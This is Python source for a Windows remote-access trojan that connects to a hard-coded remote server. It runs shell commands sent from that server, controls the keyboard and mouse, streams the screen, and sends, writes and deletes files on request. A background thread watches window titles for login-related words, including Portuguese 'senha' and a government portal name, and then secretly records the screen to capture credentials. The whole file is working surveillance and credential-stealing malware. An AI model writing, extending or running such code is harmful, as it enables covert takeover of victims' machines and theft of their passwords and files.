from utils import fm
from win32gui import GetWindowText, GetForegroundWindow
import json
from PIL import Image
from commands import cmd_handler, key_interpreter, click_interpreter, scroll_interpreter, list_directory_info
import os
import socketio
from collections import deque
from typing import Any, Deque
from tools import initialize_capture, capture_frame, exe, whoami
import asyncio
import time
import threading

sending_frames = False
automatic_frame = False
realtime_frame_wait = 0.1
send_it: Deque[Any] = deque()

sio = socketio.Client()
url = "null-hihat.onrender.com"
https = True

# end control
username = os.getenv('USERNAME')
pc_name = os.getenv('COMPUTERNAME')
ws_proto = "wss" if https else "ws"

mem_dc, img_dc, screenshot, width, height, left, top = initialize_capture()

def cmd_interpreter(json_obj):
    if json_obj['class'] and json_obj['class'] != 'default':
        fm("Class Special: " + str(json_obj['class']))
        match json_obj['type']:
            case 'control-feature':
                if json_obj['data']['feature'] == 'frame':
                    bool_expr = json_obj['data']['situation']
                    bool_value = True if bool_expr.lower() == 'true' or bool_expr == True else False
                    global sending_frames
                    sending_frames = bool_value
                    send_msg({
                        'type': 'stream-info',
                        'data': {
                            'active': sending_frames
                        }
                    })
                if json_obj['data']['feature'] == 'frame-delay':
                    fm("Frame delay")
                    global realtime_frame_wait
                    delay = float(json_obj['data']['delay'])
                    if delay > 0.9:
                        delay = 0.9
                    realtime_frame_wait = delay
                    fm(f"Frame delay set to {delay} seconds")
                    send_msg({
                        'type': 'info',
                        'data': {
                            'message': f"Frame delay set to {delay} seconds"
                        }
                    })
            case 'control-desktop':
                control_type = json_obj['data']['type']
                if control_type == "keydown":
                    key_interpreter(json_obj['data'])
                if control_type == "click":
                    click_interpreter(json_obj['data'])
                if control_type == "scroll":
                    scroll_interpreter(json_obj['data'])
            case 'downloadFile':
                file_path = json_obj['data']['filePath']
                recv_id = json_obj['by']
                try:
                    with open(file_path, 'rb') as file:
                        send_msg({
                            'type': 'info',
                            'data': {
                                'message': f'Buffering has started, the client will return the file "{os.path.basename(file_path)}" shortly.'
                            }
                        })
                        chunk_size = 1024 * 100  # 100 KB por chunk
                        while chunk := file.read(chunk_size):
                            send_msg({
                                'type': 'file_chunk',
                                'data': {
                                    'chunk': chunk
                                }
                            })
                    send_msg({
                        'type': 'file_complete',
                        'data': {
                            'fileName': os.path.basename(file_path),
                            'receiverId': recv_id
                        }
                    })
                except Exception as e:
                    send_msg({
                        'type': 'err',
                        'data': {
                            'message': f'Error reading file "{os.path.basename(file_path)}".',
                            'error': str(e)
                        }
                    })
            case 'deleteFile':
                file_path = json_obj['data']['filePath']
                try:
                    os.remove(file_path)
                    send_msg({
                        'type': 'info',
                        'data': {
                            'message': f'File "{os.path.basename(file_path)}" has been deleted.'
                        }
                    })
                except Exception as e:
                    send_msg({
                        'type': 'err',
                        'data': {
                            'message': f'Error deleting the file "{os.path.basename(file_path)}".',
                            'error': str(e)
                        }
                    })
            case 'uploadFile':
                file_path = json_obj['data']['directory']
                file_name = json_obj['data']['fileName']
                file_data = json_obj['data']['file']
                recv_id = json_obj['by']
                try:
                    full_path = os.path.join(file_path, file_name)
                    with open(full_path, 'wb') as file:
                        file.write(file_data)
                    send_msg({
                        'type': 'info',
                        'data': {
                            'message': f'File "{file_name}" has been uploaded successfully.'
                        }
                    })
                except Exception as e:
                    send_msg({
                        'type': 'err',
                        'data': {
                            'message': str(e),
                            'error': str(e)
                        }
                    })
            case 'updateExpItems':
                directory = json_obj['data']['directory']
                is_back = json_obj['data'].get('back', False)
                info = list_directory_info(directory, back=is_back)
                if info['permission_err']:
                    send_msg({
                        'type': 'err',
                        'data': {
                            'message': f'Permission error while listing the directory "{directory}"',
                            'directory': directory
                        }
                    })
                info['type'] = 'updateExpItems'
                send_msg({
                    'by': json_obj['by'],
                    'type': 'explorer',
                    'data': info
                })
    else:
        exec_result = cmd_handler(json_obj['data'])
        if not exec_result:
            send_msg({
                'type': 'err',
                'data': {
                    'message': 'Error executing command',
                    'cmd': json_obj['data']['cmdName']
                }
            })
        else:
            send_msg({
                'type': 'cmd-response',
                'data': {
                    'message': 'Command executed',
                    'cmd': json_obj['data']['cmdName']
                }
            })

def send_msg(data):
    send_it.append(data)

async def connect_sio():
    while not sio.connected:
        print("Connecting")
        try:
            sio.connect(f"{ws_proto}://{url}", wait=2, wait_timeout=2)
            print("Connected")
            return True
        except Exception as e:
            print(e)
            if sio.connected:
                return True

async def main():
    @sio.event
    def connect():
        print("Connected")
        send_msg(whoami())

    @sio.event
    def disconnect():
        print("Disconnected")
        pass

    @sio.event
    def cmd(data):
        json_msg = json.loads(data)
        cmd_interpreter(json_msg)

    @sio.event
    def cmd_terminal_input(data):
        stdout, stderr = exe(data['cmd'])
        send_msg({
            "type": "cmd_terminal_output",
            "stdout": stdout,
            "stderr": stderr,
            "by": data['by']
        })

    await connect_sio()

    async def send_messages():
        global sending_frames, automatic_frame
        while True:
            if not sio.connected:
                await connect_sio()
                continue
            if send_it.__len__() > 0:
                item = send_it[0]
                if item['type'] == 'cmd-response':
                    sio.emit('cmd-response', json.dumps(item))
                elif item['type'] == 'err':
                    sio.emit('err', json.dumps(item))
                elif item['type'] == 'warn':
                    sio.emit('warn', json.dumps(item))
                elif item['type'] == 'info':
                    sio.emit('info', json.dumps(item))
                elif item['type'] == 'whoami':
                    sio.emit('whoami', json.dumps(item))
                elif item['type'] == 'stream-info':
                    sio.emit('stream-info', json.dumps(item))
                elif item['type'] == 'cmd_terminal_output':
                    sio.emit('cmd_terminal_output', json.dumps(item))
                elif item['type'] == 'explorer':
                    sio.emit('explorer', json.dumps(item))
                elif item['type'] == 'file_chunk':
                    sio.emit('file_chunk', item['data']['chunk'])
                elif item['type'] == 'file_complete':
                    sio.emit('file_complete', json.dumps(item))
                elif item['type'] == '_record':
                    automatic_frame = True
                elif item['type'] == '_end-record':
                    if automatic_frame:
                        sio.emit('end-record', json.dumps(item))
                        automatic_frame = False
                else:
                    sio.emit('message', json.dumps(item))
                
                send_it.popleft()
            
            if automatic_frame:
                try:
                    sio.emit('record-frame', capture_frame(mem_dc, img_dc, screenshot, width, height, left, top))
                except Exception as e:
                    pass
                await asyncio.sleep(realtime_frame_wait)
            
            if sending_frames:
                try:
                    sio.emit('frame', capture_frame(mem_dc, img_dc, screenshot, width, height, left, top))
                except Exception as e:
                    pass
                await asyncio.sleep(realtime_frame_wait)

    await asyncio.gather(send_messages())

async def runner():
    while True:
        try:
            await main()
        except Exception as e:
            print(e)
            await asyncio.sleep(2)

password_occurrences = [
    "login", "senha", "password", "Sign in", "Sign up", "Log in", "Log out", 
    "Acesse sua conta", "SUAP: Sistema Unificado de Administração Pública"
]

def get_active_window_name():
    return GetWindowText(GetForegroundWindow())

def monitor_active_window():
    last_window = None
    global automatic_frame
    in_record_sleep = 6
    out_record_sleep = 0.6
    sleep_time = out_record_sleep
    
    while True:
        try:
            current_window = get_active_window_name()
            if current_window != last_window:
                last_window = current_window
            
            if any(keyword.lower() in current_window.lower() for keyword in password_occurrences):
                if sleep_time == out_record_sleep:
                    sleep_time = in_record_sleep
                if not automatic_frame:
                    send_msg({
                        'type': '_record',
                        'data': {}
                    })
            else:
                if sleep_time == in_record_sleep:
                    sleep_time = out_record_sleep
                if automatic_frame:
                    send_msg({
                        'type': '_end-record',
                        'data': {}
                    })
        except Exception as e:
            pass
        time.sleep(sleep_time)

# Start monitoring thread
maw_thread = threading.Thread(target=monitor_active_window, daemon=True)
maw_thread.start()

# Run the main application
asyncio.run(runner())